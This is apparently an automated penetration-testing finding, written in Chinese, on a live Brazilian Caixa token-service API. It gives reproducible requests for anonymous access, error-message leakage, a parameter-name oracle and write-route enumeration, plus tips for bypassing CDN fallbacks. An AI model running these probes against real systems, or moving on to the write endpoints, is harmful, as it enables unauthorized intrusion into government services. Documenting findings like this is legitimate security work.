# Sitkn/Token Conectividade MEI（/api）匿名框架异常回显与参数契约泄露

## 结论
`tokenconectividade.caixa.gov.br` 的 `/api/` 由 Spring Boot 接管，**完全匿名**（无 Cookie / 无 Authorization / 无客户端证书）即可到达业务控制器；全局异常处理器把 Spring 框架异常类名、`developerMessage`、追踪 `uuid` 与内部必填参数名原样回显；`OPTIONS` 还直接吐写路由的方法集。

同类产品常把前端藏在 mTLS 之后（如 `conectividadesocialv2`），**本出口未要求客户端证书**，这是可打的前提。

## 前置
- 能访问 Azion JNB 边缘：`--resolve <host>:443:179.191.178.65`（视出口而定，先解析确认）
- 浏览器 UA 串（本任务统一 `ARTEX_UA`）
- 零凭据
- 本机挂代理/fake-ip 时必须 `--noproxy '*'`

## 复现步骤

### 1) 前端匿名可达（环境定性）
```http
GET /sitkn_inter/ HTTP/2
Host: tokenconectividade.caixa.gov.br
User-Agent: <ARTEX_UA>
(无 Cookie / 无 Authorization / 无客户端证书)
```
回显：
```
HTTP/2 200, 864B
<title>TKN</title>
x-azion-edge-location: JNB
```

### 2) /api 越过门禁 + 框架异常回显（定性）
```http
GET /api/solicitacoes HTTP/2
Host: tokenconectividade.caixa.gov.br
Referer: https://tokenconectividade.caixa.gov.br/sitkn_inter/
User-Agent: <ARTEX_UA>
```
回显：
```json
HTTP/2 400, 361B
{"title":"O servidor encontrou um erro inesperado e não pode concluir sua solicitação.",
 "status":400,
 "detail":"Required String parameter 'cnpj' is not present",
 "timestamp":"14/11/2026 04:32:19",
 "developerMessage":"org.springframework.web.bind.MissingServletRequestParameterException",
 "uuid":"84425EE707A12594BF58E50C65D4894C9DCB39D8231EE1A09EA580B222C944BB"}
```
判据要点：400 + JSON + `detail` 里点出参数名 + `developerMessage` 是 Spring 类名 + 有 `uuid`。缺任何一条都可能是 CDN/反代兜底页。

### 3) 参数名 oracle（逐步补参）
```http
GET /api/solicitacoes?cnpj= HTTP/2   （空值，未提交任何真实证件）
→ 400: "Required String parameter 'cpf' is not present"
```
⇒ 契约是 **cnpj + cpf 双键查询**（前端方法名 `buscarDadosRepresentanteLegal`）。
继续推进：`?cnpj=&cpf=` 看下一个缺参或业务校验。

### 4) 路由与方法集（只读）
```http
OPTIONS /api/solicitacoes HTTP/2
→ 200, allow: GET,HEAD,POST

OPTIONS /api/emissoes/inseriToken HTTP/2
→ 200, allow: POST
```
写路由在框架层真实存在且未被鉴权拦截（**仅证明路由与方法集，未发送任何写请求**）。

顺带（低价值但同类站点常见）：
```http
GET /api/recaptcha → 200 {"key":"<reCAPTCHA site key>"}
```

### 5) 阴阳对照（反误报，必做）
```http
GET /api/zzznotexist9f2          → 404 JSON（Spring 默认体）
GET /sitkn_inter/zzznotexist9f2  → 404 / 196B Apache HTML
```
两者错误页族不同 ⇒ `/api` 由 Spring 应用接管且无前置门禁。
若两者返回相同内容（都是 SPA 首页、都是 200），说明打到的是边缘兜底页，结论不成立。

## 影响与边界
- 成立的部分：未认证暴露内部 API 契约（端点 + 必填参数）、框架/异常细节、可追踪 UUID；可作为写面构造的入口清单（`/api/emissoes/*` 等）。
- 未验证的部分：`cnpj+cpf` 双键查询是否会返回代表法人的 PII —— 本次按约束**未提交任何 CPF/CNPJ 值**，此为推断，不可当作已证结论。
- 该类目标继续验证时的纪律：一次性最小量、授权范围内、只读优先。

## 失败常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 200 但 body 是 HTML/SPA | 反代/CDN 兜底 | `--resolve` 钉源站或边缘 IP |
| 证书错误/代理页 | 未禁用系统代理 | `--noproxy '*'` |
| 400 但无 developerMessage | 目标改用了自定义错误页 | 改试 `Accept: text/html` 触发 Whitelabel 页 |
| 一直卡在同一缺参 | 方法或 Content-Type 不对 | 按 `OPTIONS` 的 `allow` 头决定 GET/POST 与 JSON body |

## 留痕
29 次只读请求的原始响应：`/opt/artex/data/tasks/31/i59598/responses/`
（finding_id=1657，verdict=verified，status=confirmed）